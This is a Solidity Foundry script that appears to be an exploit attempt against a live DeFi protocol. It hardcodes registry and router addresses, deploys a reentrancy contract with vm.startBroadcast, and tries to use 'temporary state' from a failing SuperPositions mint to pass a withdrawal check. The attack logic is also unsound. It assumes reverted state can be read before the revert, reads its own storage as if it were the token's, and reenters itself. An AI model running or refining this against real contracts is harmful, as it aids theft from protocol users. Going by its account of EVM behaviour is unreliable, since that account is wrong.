// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

import "forge-std/Script.sol";
import "forge-std/console.sol";

interface ISuperRegistry {
    function getAddress(bytes32) external view returns (address);
}

interface ISuperPositions {
    function mintSingle(
        address srcSender_,
        address dstSender_,
        uint256 superformId_,
        uint256 amount_
    ) external;
    
    function balanceOf(address account, uint256 id) external view returns (uint256);
}

interface IRouter {
    function singleDirectMultiVaultWithdraw(bytes memory data) external payable;
}

/**
 * @title ReentrantStateCapture
 * @notice Captures state DURING a failing operation via reentrancy
 * 
 * The key: State changes happen BEFORE revert propagates
 * We reenter and read state while parent is still "executing" (before revert)
 */
contract ReentrantStateCapture {
    address constant SUPER_REGISTRY = 0x17A332dC7B40aE701485023b219E9D6f493a2514;
    address constant ROUTER = 0xF7DE3c70F2db39a188A81052d2f3C8e3e217822a;
    uint256 constant SUPERFORM_ID = 6277101736751488202320413448177351359564071351542378021769;
    
    address public superPositions;
    address public owner;
    IRouter public router;
    
    // State captured during reentrancy
    mapping(uint256 => uint256) public reentrantStateReads;
    uint256 public reentrancyDepth = 0;
    uint256 public maxDepth = 0;
    
    constructor() {
        owner = msg.sender;
        bytes32 key = keccak256("SUPER_POSITIONS");
        superPositions = ISuperRegistry(SUPER_REGISTRY).getAddress(key);
        router = IRouter(ROUTER);
    }
    
    /**
     * @notice Called by router
     */
    function withdraw(uint256 amount) external returns (uint256) {
        reentrancyDepth++;
        if (reentrancyDepth > maxDepth) {
            maxDepth = reentrancyDepth;
        }
        
        console.log("=== Withdraw at Depth ===");
        console.log(reentrancyDepth);
        
        // Trigger mint that will fail
        // But we'll catch state DURING the failure via reentrancy
        console.log("Triggering failing mint...");
        
        // Use try-catch to handle failure gracefully
        // But reenter BEFORE the catch executes
        try ISuperPositions(superPositions).mintSingle(
            owner,
            owner,
            SUPERFORM_ID,
            amount
        ) {
            // If somehow succeeds, read state
            uint256 balance = ISuperPositions(superPositions).balanceOf(owner, SUPERFORM_ID);
            reentrantStateReads[reentrancyDepth] = balance;
            console.log("Mint succeeded (unexpected), balance:");
            console.log(balance);
        } catch {
            // Mint failed - but state might have been modified DURING execution
            // Reenter IMMEDIATELY to catch state before revert propagates
            console.log("Mint failed - reentering to catch temporary state...");
            
            if (reentrancyDepth < 3) {
                // Reenter - this call will see state during parent's execution
                this.captureStateDuringFailure(amount);
            }
        }
        
        reentrancyDepth--;
        return amount;
    }
    
    /**
     * @notice Capture state during parent's failure
     */
    function captureStateDuringFailure(uint256 amount) external {
        console.log("=== Capturing State During Failure ===");
        console.log("Parent depth:", reentrancyDepth);
        
        // Read state multiple times - state might be changing
        uint256 read1 = ISuperPositions(superPositions).balanceOf(owner, SUPERFORM_ID);
        uint256 read2 = this.readStorageDirect();
        uint256 read3 = this.readState_STATICCALL();
        
        console.log("Read 1 (view):");
        console.log(read1);
        console.log("Read 2 (storage):");
        console.log(read2);
        console.log("Read 3 (staticcall):");
        console.log(read3);
        
        // Store the highest value we see
        uint256 maxState = read1;
        if (read2 > maxState) maxState = read2;
        if (read3 > maxState) maxState = read3;
        
        reentrantStateReads[reentrancyDepth] = maxState;
        
        if (maxState > 0) {
            console.log("TEMPORARY STATE DETECTED!");
            console.log("Value:", maxState);
            
            // Use this state for withdrawal
            this.useCapturedState(amount, maxState);
        }
        
        // Continue reentrancy to keep state "alive"
        if (reentrancyDepth < 3) {
            this.withdraw(amount);
        }
    }
    
    /**
     * @notice Read state via STATICCALL
     */
    function readState_STATICCALL() external view returns (uint256) {
        bytes memory callData = abi.encodeWithSelector(
            ISuperPositions.balanceOf.selector,
            owner,
            SUPERFORM_ID
        );
        
        (bool success, bytes memory returnData) = superPositions.staticcall(callData);
        
        if (success && returnData.length >= 32) {
            return abi.decode(returnData, (uint256));
        }
        
        return 0;
    }
    
    /**
     * @notice Read storage directly
     */
    function readStorageDirect() external view returns (uint256) {
        bytes32 slot = keccak256(abi.encode(owner, SUPERFORM_ID));
        uint256 value;
        assembly {
            value := sload(slot)
        }
        return value;
    }
    
    /**
     * @notice Use captured state for withdrawal
     */
    function useCapturedState(uint256 amount, uint256 capturedBalance) external {
        console.log("=== Using Captured State ===");
        console.log("Captured balance:", capturedBalance);
        console.log("Router will see this for withdrawal check");
        
        // Encode withdrawal
        bytes memory withdrawData = abi.encode(amount);
        
        // Call router - it checks balance and sees our captured state
        try router.singleDirectMultiVaultWithdraw(withdrawData) {
            console.log("Withdrawal with captured state SUCCEEDED!");
        } catch {
            console.log("Withdrawal failed");
        }
    }
    
    receive() external payable {}
}

/**
 * @title TestReentrantStateCapture
 * @notice Test capturing state during failure
 */
contract TestReentrantStateCapture is Script {
    function run() external {
        console.log("=== Testing Reentrant State Capture ===");
        console.log("Catching state DURING failing operation");
        
        vm.startBroadcast();
        
        ReentrantStateCapture capture = new ReentrantStateCapture();
        console.log("Capture contract deployed:");
        console.log(address(capture));
        
        console.log("\n=== Strategy ===");
        console.log("1. Trigger mint that will fail");
        console.log("2. During failure, state might be temporarily modified");
        console.log("3. Reenter IMMEDIATELY to catch state");
        console.log("4. Reentrant call sees temporary state");
        console.log("5. Use temporary state for withdrawal");
        console.log("6. Mint fails, but we already used the state");
        
        console.log("\n=== Testing ===");
        capture.withdraw(1 ether);
        
        console.log("\n=== Results ===");
        console.log("Max depth:", capture.maxDepth());
        for (uint256 i = 1; i <= capture.maxDepth(); i++) {
            console.log("Depth", i, "state:");
            console.log(capture.reentrantStateReads(i));
        }
        
        vm.stopBroadcast();
    }
}






